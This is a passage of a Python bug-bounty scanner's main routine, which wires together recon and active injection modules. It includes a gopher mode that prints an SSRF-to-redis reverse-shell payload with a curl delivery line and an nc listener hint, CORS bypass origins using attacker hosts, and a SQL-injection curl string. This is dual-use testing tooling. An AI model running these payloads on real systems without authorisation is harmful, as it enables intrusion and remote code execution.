                    help="Account-B 'user:pass' — second account, for cross-account IDOR via auto-login")
    ap.add_argument("--login-url",            default="", dest="login_url",
                    help="Login page/endpoint for auto-login (default: the scanned base URL)")
    ap.add_argument("--login-api",            default="", dest="login_api",
                    help="Explicit login POST endpoint if it differs from the login page")
    ap.add_argument("--login-browser",        action="store_true", dest="login_browser",
                    help="Drive a real headless browser for auto-login (needed for SPA/JS logins; needs Playwright)")
    ap.add_argument("--auth-check-url",       default="", dest="auth_check_url",
                    help="Authenticated endpoint used to VERIFY a captured session (default: /api/me, /api/account …)")
    ap.add_argument("--tools",                action="store_true",
                    help="Audit installed offensive CLIs + print target-wired one-liners")
    ap.add_argument("--redteam",              action="store_true",
                    help="Red-team bundle: --full + --manual + all bypass modules + TLS-downgrade")
    ap.add_argument("--full",                 action="store_true", help="Enable ALL optional modules (passive + active modules, but NOT --active OOB probes / all-hosts / cvemap)")
    ap.add_argument("--everything", "--all",   action="store_true", dest="everything",
                    help="THE one-command maximal run: aggressive (= --full + --active) + --all-hosts + "
                         "--ports top1000 + --cvemap + --cve-feed + HTML/JSON/SARIF. Authorised targets only.")
    # ── v4.0: profiles, concurrency, safety gate, output ──────────────────────
    ap.add_argument("--profile",              choices=["passive","safe","aggressive"], default=None,
                    help="passive=read-only recon; safe=+non-destructive probes; aggressive=+injection/active (implies --active)")
    ap.add_argument("--active",               action="store_true",
                    help="Allow intrusive out-of-band probes (e.g. active SSRF callback dispatch). Authorised targets only.")
    ap.add_argument("--threads",              type=int, default=20, help="Concurrent workers (default 20)")
    ap.add_argument("--rate",                 type=float, default=0.0, help="Global requests/sec cap (0 = unlimited)")
    ap.add_argument("--retries",              type=int, default=2, help="Retry attempts on transient network errors")
    ap.add_argument("--timeout",              type=int, default=TIMEOUT, help=f"Per-request timeout seconds (default {TIMEOUT})")
    ap.add_argument("--verbose",              action="store_true", help="Show per-host errors during concurrent phases")
    ap.add_argument("--html",                 action="store_true", help="Also write a self-contained HTML report")
    ap.add_argument("--no-exploit",           action="store_true", dest="no_exploit",
                    help="Do not attach exploitation plans / generate PoC files")
    # ── v4.0: AI triage (folds in the old claude_hunter.py / artemis_triage.py) ─
    ap.add_argument("--ai-triage",            action="store_true", dest="ai_triage",
                    help="Run 3-phase AI triage on findings (auto-detects Ollama/Groq/Anthropic)")
    ap.add_argument("--ai-plan",              action="store_true", dest="ai_plan",
                    help="Generate an AI prioritised attack plan from the findings")
    ap.add_argument("--ai-analyze",           action="store_true", dest="ai_analyze",
                    help="AI deep-analysis of the WHOLE scan: what the scanner missed, "
                         "deeper manual leads, plausible chains, final analyst report")
    ap.add_argument("--ai-provider",          default="auto", choices=["auto","ollama","groq","anthropic"],
                    help="AI provider for triage/plan (default auto)")
    ap.add_argument("--ai-model",             default="", help="Override AI model name")
    ap.add_argument("--no-ai-verify",         action="store_true", dest="no_ai_verify",
                    help="Disable the cross-model adversarial verification of CONFIRMED High/Critical "
                         "findings (by default a DIFFERENT model re-judges them to kill false positives)")
    ap.add_argument("--ai-min-sev",           default="Medium", dest="ai_min_sev",
                    choices=["Critical","High","Medium","Low","Info"],
                    help="Only AI-triage findings at or above this severity (default Medium)")
    ap.add_argument("--github-repo",          help="GitHub repo (owner/repo)")
    ap.add_argument("--github-token",         default=os.environ.get("GITHUB_TOKEN",""))
    ap.add_argument("--securitytrails-key",   default=os.environ.get("SECURITYTRAILS_API_KEY",""))
    ap.add_argument("--no-subdomains",        action="store_true")
    ap.add_argument("--out",                  default="")
    ap.add_argument("--out-dir",              default=".")
    ap.add_argument("--json",                 action="store_true")
    ap.add_argument("--sarif",                action="store_true",
                    help="Also write a SARIF 2.1.0 report (CI / code-scanning ingestion)")
    ap.add_argument("--import-dalfox",        default="", dest="import_dalfox")
    ap.add_argument("--import-nuclei",        default="", dest="import_nuclei")
    ap.add_argument("--min-confidence",       type=float, default=0.8, dest="min_confidence")
    args = ap.parse_args()

    # ── --gopher: generate an SSRF→backend payload and exit (no scan) ─────────
    if args.gopher:
        res = make_gopher_payload(args.gopher, host=args.gopher_host, port=args.gopher_port,
                                  rhost=args.gopher_rhost, rport=args.gopher_rport, cmd=args.gopher_cmd)
        if isinstance(res, dict):
            print(res.get("note") or res.get("error") or res)
            return 0 if res.get("note") else 2
        print(f"# gopher {args.gopher} payload (edit host/ATTACKER as needed):")
        print(res)
        if args.gopher in ("redis", "redis-rev"):
            print("\n# Deliver via the SSRF sink, e.g.:  curl 'https://TARGET/?url=" + res + "'")
            print("# Then (redis-rev) start a listener:  nc -lvnp " + str(args.gopher_rport))
        return 0

    if not args.target:
        ap.error("the following argument is required: -t/--target (unless --gopher is used)")

    # ── --everything / --all: the single maximal command (cascades below) ─────
    if getattr(args, "everything", False):
        args.profile = "aggressive"          # → --full + --active (intrusive probes on)
        args.all_hosts = True                # every live subdomain
        args.cvemap = True                   # external CVE-DB enrichment
        args.html = args.json = args.sarif = True
        if not args.ports:
            args.ports = "top1000"
        if not args.oob and not args.ssrf_callback and args.no_oob_auto:
            console.print("[yellow]--everything runs --active blind probes but --no-oob-auto is set. For OOB "
                          "confirmation, drop --no-oob-auto (auto interactsh) or add --ssrf-callback.[/yellow]"
                          if HAS_RICH else
                          "NOTE: --no-oob-auto set; blind SSRF/RCE will stay UNCONFIRMED.")

    # ── Scan profiles: convenience bundles of module flags + safety gate ──────
    if args.profile == "passive":
        # Read-only recon only: no injection, no active probes.
        for m in ["js","s3","graphql","waf","wayback","param_mine","cve","lib_versions"]:
            setattr(args, m, True)
    elif args.profile == "safe":
        for m in ["js","s3","graphql","waf","wayback","param_mine","cve","lib_versions",
                  "open_redirect","idor","lfi_xxe","race","cache_poison","nuclei",
                  "access_bypass","tls_downgrade","xss"]:
            setattr(args, m, True)
        if not args.ports:
            args.ports = "top100"
    elif args.profile == "aggressive":
        args.full = True
        args.active = True

    # --redteam: full coverage + manual playbook + every bypass module + deep injection
    if args.redteam:
        args.full = True
        args.manual = args.tools = args.deep = args.content = True
        args.access_bypass = args.tls_downgrade = True
        args.all_hosts = True
        if not args.ports:
            args.ports = "top1000"
        args.cvemap = True

    # --full enables every module
    if args.full:
        args.nuclei = args.js = args.s3 = args.graphql = args.waf = True
        args.ssrf = args.open_redirect = args.ssti = args.proto_pollution = True
        args.race = args.idor = args.lfi_xxe = args.wayback = args.param_mine = True
        args.cve = args.idn = args.cache_poison = args.lib_versions = True
        args.access_bypass = args.tls_downgrade = args.xss = True
        args.manual = args.tools = args.deep = args.cve_feed = args.content = True
        args.auto_manual = True
        if not args.ports:
            args.ports = "top100"

    # --deep needs the discovery modules to have something to test
    if args.deep:
        args.wayback = args.param_mine = args.js = True
    # OOB host defaults to the SSRF callback
    if not args.oob and args.ssrf_callback:
        args.oob = args.ssrf_callback

    # ── Managed OOB session ───────────────────────────────────────────────────
    # When active probing is on and the user gave NO explicit callback, spawn a
    # managed interactsh session so blind SSRF/RCE probes self-confirm instead of
    # emitting "watch your listener" noise. Falls back silently if the client is
    # absent or the OOB servers are unreachable (then static --ssrf-callback, if
    # any, still works).
    if args.active and not args.oob and not args.no_oob_auto:
        if tool_path("interactsh-client"):
            _sess = OOBSession()
            console.print("  → spawning managed interactsh session for OOB auto-confirmation …")
            if _sess.start():
                OOB_SESSION = _sess
                args.oob = _sess.domain
                console.print(f"  ✓ managed OOB domain: [cyan]{_sess.domain}[/cyan]"
                              if HAS_RICH else f"  managed OOB domain: {_sess.domain}")
            else:
                console.print("  ⚠ managed interactsh failed to start — OOB auto-confirm disabled")
        else:
            console.print("  ⚠ interactsh-client not found — OOB auto-confirm disabled "
                          "(install it or pass --ssrf-callback)")

    # Configure the shared HTTP layer (connection pool, rate limit, retries, gate).
    # Unauthenticated by design: no cookies/session/auth headers are ever sent.
    configure_http(threads=args.threads, rate=args.rate, retries=args.retries,
                   timeout=args.timeout, active=args.active, verbose=args.verbose)

    domain   = args.target.replace("https://","").replace("http://","").split("/")[0]
    base_url = args.url or f"https://{domain}"
    out_dir  = Path(args.out_dir); out_dir.mkdir(parents=True, exist_ok=True)
    stem     = args.out or f"{domain.replace('.','_')}_{datetime.datetime.now(datetime.timezone.utc).strftime('%Y%m%d_%H%M')}"
    md_path  = out_dir / f"{stem}.md"
    jp       = out_dir / f"{stem}.json"

    result = ScanResult(target=domain)
    all_findings, all_passed = [], []

    # Injection modules are active-by-nature; warn so scope/authorisation is explicit.
    injection_on = [m for m in ["ssti","open_redirect","proto_pollution","cache_poison","waf"]
                    if getattr(args, m, False)] + (["ssrf-oob"] if (args.ssrf_callback and args.active) else [])
    prof = args.profile or ("full" if args.full else "core")
    if HAS_RICH:
        mods_on = [m for m in ["nuclei","js","s3","graphql","waf","ssrf","ssti","open_redirect",
                               "proto_pollution","cache_poison","lib_versions","idor","race",
                               "lfi_xxe","cve","idn","wayback","param_mine"] if getattr(args,m,False)]
        warn = (f"\n[bold yellow]⚠ Active/injection modules enabled:[/bold yellow] {', '.join(injection_on)}"
                if injection_on else "")
        console.print(Panel(
            f"[bold cyan]bounty_recon.py[/bold cyan] v{VERSION}  (profile: {prof})\n"
            f"Target   : [bold]{domain}[/bold]\n"
            f"Base URL : {base_url}\n"
            f"Threads  : {HTTP_CFG['threads']}   Rate: {HTTP_CFG['rate'] or 'unlimited'} req/s   Retries: {HTTP_CFG['retries']}\n"
            f"Modules  : {', '.join(mods_on) if mods_on else 'core only'}"
            f"{warn}",
            title=f"🔍 Bug Bounty Recon v{VERSION} — authorised targets only"))
    else:
        print(f"\n{'='*55}\nbounty_recon.py v{VERSION} | {domain} | profile={prof}\n{'='*55}")
        if injection_on:
            print(f"⚠ Active/injection modules enabled: {', '.join(injection_on)} — authorised targets only")

    # 0. External tool audit (needed for the manual playbook too)
    tool_rows = check_external_tools(domain, org=(args.github_repo or "").split("/")[0])
    if args.tools:
        print_tool_audit(tool_rows)

    # 1. Subdomains
    if not args.no_subdomains:
        console.print("\n[bold]1. Subdomain Enumeration[/bold]" if HAS_RICH else "\n1. Subdomain Enumeration")
        result.subdomains = enum_subdomains(domain, args.securitytrails_key)
    else:
        result.subdomains = [domain]

    # 2. DNS + takeover
    console.print("\n[bold]2. DNS + Takeover + IDN[/bold]" if HAS_RICH else "\n2. DNS")
    _sub_cap = 10000 if getattr(args, "all_hosts", False) else max(40, args.max_hosts * 3)
    dns_records = resolve_dns(result.subdomains[:_sub_cap])
    result.dns_records = dns_records
    for host, rec in list(dns_records.items())[:10]:
        s = "✓" if rec["live"] else "✗"
        console.print(f"  {s} {host} A={rec['A'][:2]}")
        if rec["CNAME"]:
            to = check_dns_takeover(host, rec["CNAME"])
            if to:
                all_findings.append({"severity":"Critical","category":"dns-takeover","title":f"DNS takeover — {to['service']}","url":f"https://{host}","evidence":f"CNAME {to['cname']} → unclaimed {to['service']}","command":to["command"],"remediation":"Claim service or remove dangling CNAME"})
    for df in audit_dns_security(domain):
        all_findings.append(df)

    if args.idn:
        console.print("  → IDN homoglyph check")
        for idn_f in check_idn_homoglyphs(domain):
            all_findings.append(idn_f)

    # 3. Live hosts + tech
    console.print("\n[bold]3. Live Hosts + Tech Fingerprint[/bold]" if HAS_RICH else "\n3. Live Hosts")
    _host_cap = 10000 if getattr(args, "all_hosts", False) else max(1, args.max_hosts)
    candidate = [h for h,r in dns_records.items() if r["live"]] or [domain]
    live = check_live(candidate[:max(_host_cap, 20)])
    result.live_hosts = live
    console.print(f"  {len(live)} live host(s)")
    for lh in live[:_host_cap]:
        h_resp, html_body = {}, ""
        try:
            _, h_resp, raw_b = http_get(lh["url"], timeout=6)
            html_body = raw_b.decode("utf-8","replace")
        except Exception: pass
        techs = deep_fingerprint_tech(lh["url"], h_resp, html_body)
        if techs: result.technologies[lh["host"]] = techs

    scan_urls = list({h["url"] for h in live}) or [base_url]
    primary   = args.url or scan_urls[0]
    # cov_hosts: the full set of live hosts the per-host modules iterate (every
    # subdomain, up to the cap) — replaces the old scan_urls[:3]/[:5] limits.
    cov_hosts = scan_urls[:_host_cap]
    console.print(f"  → per-host modules will cover {len(cov_hosts)} host(s)"
                  if HAS_RICH else f"  covering {len(cov_hosts)} host(s)")

    # 3b. Port scan (in-process TCP connect) — feeds banners into tech/CVE
    if getattr(args, "ports", ""):
        console.print(f"\n[bold]3b. Port Scan ({args.ports})[/bold]" if HAS_RICH else f"\n3b. Port Scan ({args.ports})")
        seen_ps_hosts = set()
        for url in cov_hosts:
            ph = re.sub(r'^https?://', '', url).split('/')[0].split(':')[0]
            if ph in seen_ps_hosts:
                continue
            seen_ps_hosts.add(ph)
            pf = scan_ports(ph, spec=args.ports)
            for f in pf:
                all_findings.append(f)
                # surface interesting service banners to the tech fingerprint
                if f.get("banner"):
                    result.technologies.setdefault(ph, [])
                    tag = f"{f['service']}: {f['banner'][:40]}"
                    if tag not in result.technologies[ph]:
                        result.technologies[ph].append(tag)
            openc = len(pf)
            console.print(f"  {ph}: {openc} open port(s)")

    # 4. WAF fingerprinting
    if args.waf:
        console.print("\n[bold]4. WAF Fingerprinting[/bold]" if HAS_RICH else "\n4. WAF")
        for url in scan_urls[:3]:
            host = urlparse(url).netloc
            waf = fingerprint_waf(url)
            result.waf_detected[host] = waf
            if waf["vendor"]:
                console.print(f"  🛡  {host}: {waf['vendor']} (confidence: {waf['confidence']})")
                all_findings.append({"severity":"Info","category":"waf","title":f"WAF detected: {waf['vendor']}","url":url,"evidence":f"Vendor: {waf['vendor']} | Confidence: {waf['confidence']}","command":f'curl -si "{url}?id=1\\x27OR\\x271=1"',"remediation":"WAF present — use bypass techniques listed in report"})

    # 5. Endpoint sweep
    console.print("\n[bold]5. Sensitive Endpoint Sweep[/bold]" if HAS_RICH else "\n5. Endpoints")
    for url in cov_hosts:
        ep_f, ep_p = sweep_endpoints(url)
        for f in ep_f:
            sev = endpoint_severity(f["url"])
            leaf = f["url"].split("/")[-1] or "(root)"
            label = "Reachable endpoint" if sev == "Info" else "Sensitive endpoint"
            rem = ("Public file — informational only; no action usually needed."
                   if sev == "Info" else "Restrict to internal, require auth, or remove from webroot.")
            all_findings.append({"severity":sev,"category":"exposure",
                "title":f"{label}: {leaf}","url":f["url"],"command":f["command"],
                "evidence":f"HTTP 200 | {f['content_type']} | {f['snippet'][:100]}","remediation":rem})
        all_passed.extend(ep_p)

    # 6. Security headers + cookies
    console.print("\n[bold]6. Security Headers & Cookie Audit[/bold]" if HAS_RICH else "\n6. Headers + Cookies")
    for url in cov_hosts:
        hf, hp = check_headers(url)
        # Consolidate all *missing* security headers for this host into ONE finding
        # (a triager does not want 6-9 separate Low rows per host). Specific CSP
        # directive issues and server-version leaks stay as their own findings.
        missing = [f for f in hf if f["header"] in REQUIRED_HEADERS]
        other   = [f for f in hf if f["header"] not in REQUIRED_HEADERS]
        if missing:
            names = [f["header"] for f in missing]
            grp_sev = "Medium" if any(f["severity"] == "Medium" for f in missing) else "Low"
            all_findings.append({"severity":grp_sev,"category":"headers",
                "title":f"Missing security headers ({len(names)})","url":url,
                "command":f'curl -sI "{url}"',
                "evidence":"Absent: " + ", ".join(names),
                "remediation":"Add the headers at the edge/CDN. Note: on most bug-bounty programs "
                              "missing headers are informational and not independently rewarded."})
        for f in other:
            all_findings.append({"severity":f["severity"],"category":"headers",
                "title":f"Header: {f['header']}","url":f.get("url",url),
                "command":f.get("command",""),"evidence":f.get("evidence",""),
                "remediation":f.get("remediation","")})
        all_passed.extend(hp)
        try:
            _, resp_hdrs, _ = http_get(url, timeout=8)
            sc = resp_hdrs.get("set-cookie","")
            if sc:
                for s in sc.splitlines():
                    c_name = s.split("=")[0].strip() if "=" in s else "unknown"
                    c_val  = s.split("=")[1].split(";")[0].strip() if "=" in s else ""
                    for cf in audit_cookie(c_name, c_val, s, url): all_findings.append(cf)
        except Exception: pass

    # 7. TLS
    console.print("\n[bold]7. TLS Check[/bold]" if HAS_RICH else "\n7. TLS")
    tls_hosts = list({u.split("://")[1].split("/")[0] for u in scan_urls if "https" in u}) or [domain]
    for host in tls_hosts[:5]:
        tf, tp = check_tls(host)
        for f in tf: all_findings.append({"severity":f["severity"],"category":"tls","title":f"TLS: {f['detail']}","url":f"https://{f['host']}","command":f.get("command",""),"evidence":f["detail"],"remediation":f.get("remediation","")})
        all_passed.extend(tp)

    # 8. CORS
    console.print("\n[bold]8. CORS Check[/bold]" if HAS_RICH else "\n8. CORS")
    sub_origins = [f"https://{s}" for s in result.subdomains[:5]]
    # CORS bypass matrix: arbitrary origin, null, trusted-prefix/suffix tricks,
    # and a bare sibling subdomain — the common reflected-origin weaknesses.
    bypass_origins = [
        "https://evil.example.com", "null",
        f"https://attacker.{domain}",
        f"https://{domain}.evil.example.com",   # suffix-match bypass
        f"https://evil{domain}",                # prefix/substring bypass
        f"https://{domain}.attacker.com",
    ]
    test_origins = list(set(args.cors_origins + sub_origins + bypass_origins))
    # Dedupe host-wide CORS behaviour: the edge usually reflects the same way on
    # every endpoint, so collapse identical reflections into ONE finding that
    # lists the affected endpoints (fixes the 'one finding per origin×URL' storm).
    cors_seen = {}
    for curl in [primary+p for p in ["/api/v1/health","/api/health",""]][:3]:
        for cf in check_cors(curl, test_origins[:8]):
            sig = (cf["severity"], cf["origin"][:60])
            if sig in cors_seen:
                cors_seen[sig]["_urls"].append(curl); continue
            cors_seen[sig] = {"severity":cf["severity"],"category":"cors",
                "title":f"CORS reflected-origin: {cf['origin'][:70]}","url":curl,
                "command":cf["command"],"evidence":cf["evidence"],
                "remediation":cf["remediation"],"_urls":[curl]}
    for entry in cors_seen.values():
        urls = entry.pop("_urls")
        if len(urls) > 1:
            short = ", ".join((u.rsplit("/",1)[-1] or "/") for u in urls[:5])
            entry["evidence"] += f" | Same behaviour on {len(urls)} endpoints ({short}) → likely edge/CDN-wide, not per-endpoint."
        all_findings.append(entry)

    # 9. JWKS / source maps
    console.print("\n[bold]9. Exposure Check[/bold]" if HAS_RICH else "\n9. Exposures")
    for url in cov_hosts:
        for ef in check_exposures(url):
            all_findings.append({"severity":ef["severity"],"category":"exposure","title":ef["title"],"url":ef["url"],"command":ef["command"],"evidence":f"{ef.get('content_type','')} | {ef.get('snippet','')}","remediation":ef["remediation"]})

    # 9b. Spring Actuator secret extraction (env/configprops/heapdump)
    console.print("\n[bold]9b. Spring Actuator Secrets[/bold]" if HAS_RICH else "\n9b. Actuator")
    for url in cov_hosts:
        for af in audit_actuator(url):
            all_findings.append(af)

    # 9c. Content discovery — hidden folders/files per host + secret extraction
    if getattr(args, "content", False):
        console.print("\n[bold]9c. Content Discovery (hidden folders/files)[/bold]" if HAS_RICH else "\n9c. Content Discovery")
        cd_forbidden = []
        for url in cov_hosts:
            res = discover_content(url)
            for cf in res["findings"]:
                all_findings.append(cf)
            cd_forbidden.extend(res["forbidden"])
            if res["hits"]:
                console.print(f"  {url}: {len(res['hits'])} path(s), "
                              f"{len(res['forbidden'])} forbidden, "
                              f"{len(res['findings'])} finding(s)")
        # feed discovered 401/403 paths into the access-control bypass engine
        if getattr(args, "access_bypass", False) and cd_forbidden:
            for fu in list(dict.fromkeys(cd_forbidden))[:40]:
                for bf in detect_access_control_bypass(fu):
                    all_findings.append(bf)

    # 10. GraphQL
    if args.graphql:
        console.print("\n[bold]10. GraphQL Audit[/bold]" if HAS_RICH else "\n10. GraphQL")
        for gf in audit_graphql(primary): all_findings.append(gf)

    # 11. SSRF
    if args.ssrf or args.ssrf_callback:
        console.print("\n[bold]11. SSRF Detection[/bold]" if HAS_RICH else "\n11. SSRF")
        for url in scan_urls[:3]:
            for sf in detect_ssrf_params(url, args.ssrf_callback): all_findings.append(sf)

    # 12. Open Redirect
    if args.open_redirect:
        console.print("\n[bold]12. Open Redirect Detection[/bold]" if HAS_RICH else "\n12. Open Redirect")
        for url in scan_urls[:3]:
            for rf in detect_open_redirects(url): all_findings.append(rf)

    # 12b. Reflected-XSS surface (canary + metachar reflection matrix)
    if getattr(args, "xss", False):
        console.print("\n[bold]12b. Reflected-XSS Surface[/bold]" if HAS_RICH else "\n12b. Reflected-XSS Surface")
        for url in scan_urls[:5]:
            for xf in detect_reflected_xss(url): all_findings.append(xf)

    # 13. SSTI
    if args.ssti:
        console.print("\n[bold]13. SSTI Canary[/bold]" if HAS_RICH else "\n13. SSTI")
        for url in scan_urls[:3]:
            for sf in detect_ssti(url): all_findings.append(sf)

    # 14. Prototype Pollution
    if args.proto_pollution:
        console.print("\n[bold]14. Prototype Pollution[/bold]" if HAS_RICH else "\n14. Proto Pollution")
        for url in scan_urls[:3]:
            for pf in detect_prototype_pollution(url): all_findings.append(pf)

    # 15. Race Conditions
    if args.race:
        console.print("\n[bold]15. Race Condition Hints[/bold]" if HAS_RICH else "\n15. Race Conditions")
        for url in scan_urls[:3]:
            for rf in detect_race_candidates(url): all_findings.append(rf)

    # 16. IDOR candidates
    if args.idor:
        console.print("\n[bold]16. IDOR Candidates[/bold]" if HAS_RICH else "\n16. IDOR")
        for url in scan_urls[:3]:
            for idf in detect_idor_candidates(url): all_findings.append(idf)

    # 17. LFI / XXE surface
    if args.lfi_xxe:
        console.print("\n[bold]17. LFI & XXE Surface[/bold]" if HAS_RICH else "\n17. LFI/XXE")
        for url in scan_urls[:3]:
            for lf in detect_lfi_xxe_surface(url): all_findings.append(lf)

    # 17b. Cache poisoning (Host-override reflection)
    if args.cache_poison:
        console.print("\n[bold]17b. Cache Poisoning Probe[/bold]" if HAS_RICH else "\n17b. Cache Poisoning")
        for url in scan_urls[:3]:
            for cf in detect_cache_poisoning(url): all_findings.append(cf)

    # 17c. Outdated front-end libraries (retire.js-lite)
    if args.lib_versions:
        console.print("\n[bold]17c. Outdated JS Libraries[/bold]" if HAS_RICH else "\n17c. Outdated Libs")
        for url in scan_urls[:3]:
            for lf in detect_js_lib_versions(url): all_findings.append(lf)

    # 17d. Access-control bypass on 401/403 endpoints (path-norm + header spoof)
    if getattr(args, "access_bypass", False):
        console.print("\n[bold]17d. Access-Control Bypass[/bold]" if HAS_RICH else "\n17d. Access-Control Bypass")
        ac_targets = list(dict.fromkeys(cov_hosts + [lh["url"] for lh in live]))
        for url in ac_targets:
            for bf in detect_access_control_bypass(url): all_findings.append(bf)

    # 17e. HTTPS → cleartext HTTP downgrade
    if getattr(args, "tls_downgrade", False):
        console.print("\n[bold]17e. TLS Downgrade[/bold]" if HAS_RICH else "\n17e. TLS Downgrade")
        for lh in live:
            for tf in detect_tls_downgrade(lh["url"]): all_findings.append(tf)

    # 18. JS secrets + endpoints
    all_endpoints, all_routes = set(), set()
    if args.js:
        console.print("\n[bold]18. JS Secrets & Endpoints[/bold]" if HAS_RICH else "\n18. JS Secrets")
        js_urls = []
        for _hurl in cov_hosts[:8]:                 # collect JS across hosts, not just primary
            ju_list, nxt_routes = collect_js_urls(_hurl)
            js_urls.extend(ju_list)
            all_routes.update(nxt_routes)
        js_urls = list(dict.fromkeys(js_urls))
        all_oauth = set()
        for ju in js_urls[:60]:
            sec_list, ep_list = scan_js_secrets(ju)
            all_endpoints.update(ep_list)
            try:
                _, _, js_body = http_get(ju, timeout=8)
                all_oauth.update(extract_oauth_and_redirects(js_body.decode("utf-8","replace")))
            except Exception: pass
            for sf in sec_list:
                all_findings.append({"severity":sf["severity"],"category":"js-secrets","title":f"Secret in JS: {sf.get('type',sf.get('detail',''))}","url":sf["url"],"command":sf.get("command",""),"evidence":f"{sf.get('detail','')} | Sample: {sf.get('sample','')}","remediation":sf.get("remediation","")})
        if all_oauth: result.oauth_params = sorted(list(all_oauth))

    # 19. Wayback + param mining
    if args.wayback or args.param_mine:
        console.print("\n[bold]19. Wayback Machine + Param Mining[/bold]" if HAS_RICH else "\n19. Wayback")
        wb_urls = fetch_wayback_params(domain)
        console.print(f"  Found {len(wb_urls)} historical parameterised URL(s)")
        all_endpoints.update(wb_urls[:200])
        if args.param_mine:
            live_param_urls = [lh["url"] for lh in live]
            all_params = mine_parameters(wb_urls + live_param_urls)
            result.parameters = all_params
            console.print(f"  Mined {len(all_params)} unique parameter name(s)")

    result.routes    = sorted(list(all_routes))
    result.endpoints = sorted(list(all_endpoints))

    # 19b. DEEP active injection across the WHOLE discovered parameter surface
    if getattr(args, "deep", False):
        console.print("\n[bold]19b. Deep Active Injection[/bold]" if HAS_RICH else "\n19b. Deep Injection")
        dtargets = active_param_targets(result, scan_urls, base_url)
        console.print(f"  Testing {len(dtargets)} parameterised URL(s) "
                      f"[{'ACTIVE: time/cmdi/OOB on' if args.active else 'safe: error/boolean/diff only'}]")
        for df in run_deep_injection(dtargets, oob=args.oob, active=args.active):
            all_findings.append(df)
        # reflected-XSS + SSTI across every discovered parameterised URL, not just base
        for u in dtargets[:20]:
            for xf in detect_reflected_xss(u): all_findings.append(xf)
            for sf in detect_ssti(u):          all_findings.append(sf)

    # 19c. AUTO-MANUAL — run the by-hand playbook across the full surface.
    #      Placed before the OOB poll (below) so blind probes it mints get
    #      promoted-or-dropped with the rest. Runs last among the recon modules so
    #      result.endpoints / result.parameters are already populated.
    if getattr(args, "auto_manual", False):
        console.print("\n[bold]19c. Auto-Manual Playbook[/bold]" if HAS_RICH else "\n19c. Auto-Manual Playbook")
        # Turn --creds-a/--creds-b into verified sessions (auto-login) before probing,
        # so the user never has to paste a token. Raw --auth-a/-b still take priority.
        if getattr(args, "creds_a", "") or getattr(args, "creds_b", ""):
            resolve_auto_auth(args, base_url)
        for mf in run_auto_manual(result, scan_urls, base_url, domain, args):
            all_findings.append(mf)

    # 20. S3
    if args.s3:
        console.print("\n[bold]20. Cloud Storage Check[/bold]" if HAS_RICH else "\n20. Cloud Storage")
        for sf in check_s3_buckets(domain):
            all_findings.append({"severity":sf["severity"],"category":"s3","title":f"Cloud storage: {sf['detail']}","url":f"https://{sf['bucket']}.s3.amazonaws.com","command":sf.get("command",""),"evidence":sf.get("snippet",""),"remediation":sf.get("remediation","")})

    # 21. GitHub
    if args.github_repo and args.github_token:
        console.print("\n[bold]21. GitHub Recon[/bold]" if HAS_RICH else "\n21. GitHub")
        import_findings = []
        headers = {"Authorization":f"token {args.github_token}","Accept":"application/vnd.github.v3+json"}
        for pat in ["password","secret","api_key","apikey","token"][:5]:
            try:
                st, _, b = http_get(f"https://api.github.com/search/code?q={pat}+repo:{args.github_repo}", headers=headers, timeout=10)
                if st == 200:
                    data = json.loads(b); total = data.get("total_count",0)
                    if total > 0:
                        all_findings.append({"severity":"High","category":"github","title":f"GitHub: {total} matches for '{pat}' in {args.github_repo}","url":f"https://github.com/{args.github_repo}","command":f"gh search code '{pat}' --repo {args.github_repo}","evidence":f"{total} matches found","remediation":"Rotate secret; use GitHub secret scanning"})
            except Exception: pass

    # 22. nuclei
    if args.nuclei:
        console.print("\n[bold]22. nuclei Scan[/bold]" if HAS_RICH else "\n22. nuclei")
        for url in scan_urls[:3]:
            for n in run_nuclei(url, out_dir, include_cve=args.cve,
                                update_templates=getattr(args, "update_templates", False)):
                if "error" in n: all_passed.append(f"nuclei: {n['error']}")
                else: all_findings.append(n)

    # 23. CVE fingerprints (version-verified; CISA KEV cross-checked)
    if args.cve:
        console.print("\n[bold]23. CVE Fingerprints (version-verified)[/bold]" if HAS_RICH else "\n23. CVE")
        kev_ids = set()
        if not getattr(args, "no_kev", False):
            kev_ids = fetch_kev_catalog(out_dir)
            if kev_ids:
                console.print(f"  CISA KEV catalogue loaded: {len(kev_ids)} actively-exploited CVE ids")
        for url in cov_hosts:
            for cf in check_cve_fingerprints(url, kev_ids=kev_ids): all_findings.append(cf)

    # 23b. Live NVD CVE feed — fresh CVEs matched to detected technologies
    if getattr(args, "cve_feed", False):
        console.print("\n[bold]23b. Live CVE Feed (NVD)[/bold]" if HAS_RICH else "\n23b. CVE Feed")
        feed = run_cve_feed(result)
        console.print(f"  {len(feed)} fresh CVE lead(s) from NVD for detected tech")
        for cf in feed: all_findings.append(cf)

    # 23c. cvemap enrichment (optional external CLI, keyed to detected tech)
    if getattr(args, "cvemap", False):
        console.print("\n[bold]23c. cvemap enrichment[/bold]" if HAS_RICH else "\n23c. cvemap")
        kws = set()
        for techs in (result.technologies or {}).values():
            for t in techs:
                tok = re.split(r"[\s/:]+", str(t))[0].strip().lower()
                if tok and len(tok) >= 3:
                    kws.add(tok)
        cm = run_cvemap(kws)
        errs = [x for x in cm if x.get("error")]
        if errs:
            console.print(f"  {errs[0]['error']}")
        else:
            console.print(f"  {len(cm)} cvemap CVE lead(s) for detected tech")
            for cf in cm: all_findings.append(cf)

    # 24. Import Dalfox
    if args.import_dalfox:
        p = Path(args.import_dalfox)
        if p.exists():
            df = parse_dalfox_output(p.read_text(encoding="utf-8",errors="replace"), args.min_confidence)
            all_findings.extend(df)
            console.print(f"  Imported {len(df)} Dalfox finding(s)")

    # 25. Import nuclei JSONL
    if args.import_nuclei:
        p = Path(args.import_nuclei)
        if p.exists():
            nf = parse_nuclei_jsonl(p.read_text(encoding="utf-8",errors="replace"))
            all_findings.extend(nf)
            console.print(f"  Imported {len(nf)} nuclei finding(s)")

    # ── Managed OOB correlation ───────────────────────────────────────────────
    # Poll the interactsh stream: promote every probe whose marker received an
    # interaction to a CONFIRMED finding bound to its exact URL+param, and drop
    # the probes that never fired (we watched — nothing came — so it is not a bug).
    if OOB_SESSION is not None:
        console.print("\n  → polling managed interactsh for OOB confirmations …")
        hits = OOB_SESSION.poll_hits()
        kept, confirmed, dropped = [], 0, 0
        for f in all_findings:
            mk = f.get("_oob_marker")
            if not mk:
                kept.append(f); continue
            if mk in hits:
                info = hits[mk]
                cls  = f.get("_oob_class", "SSRF")
                cl   = cls.lower()
                # RCE-class (cmdi / Log4Shell / blind SSTI) = Critical; SSRF/XXE = High.
                crit = any(t in cl for t in ("command injection", "rce", "jndi", "log4shell", "ssti"))
                f["severity"] = "Critical" if crit else "High"
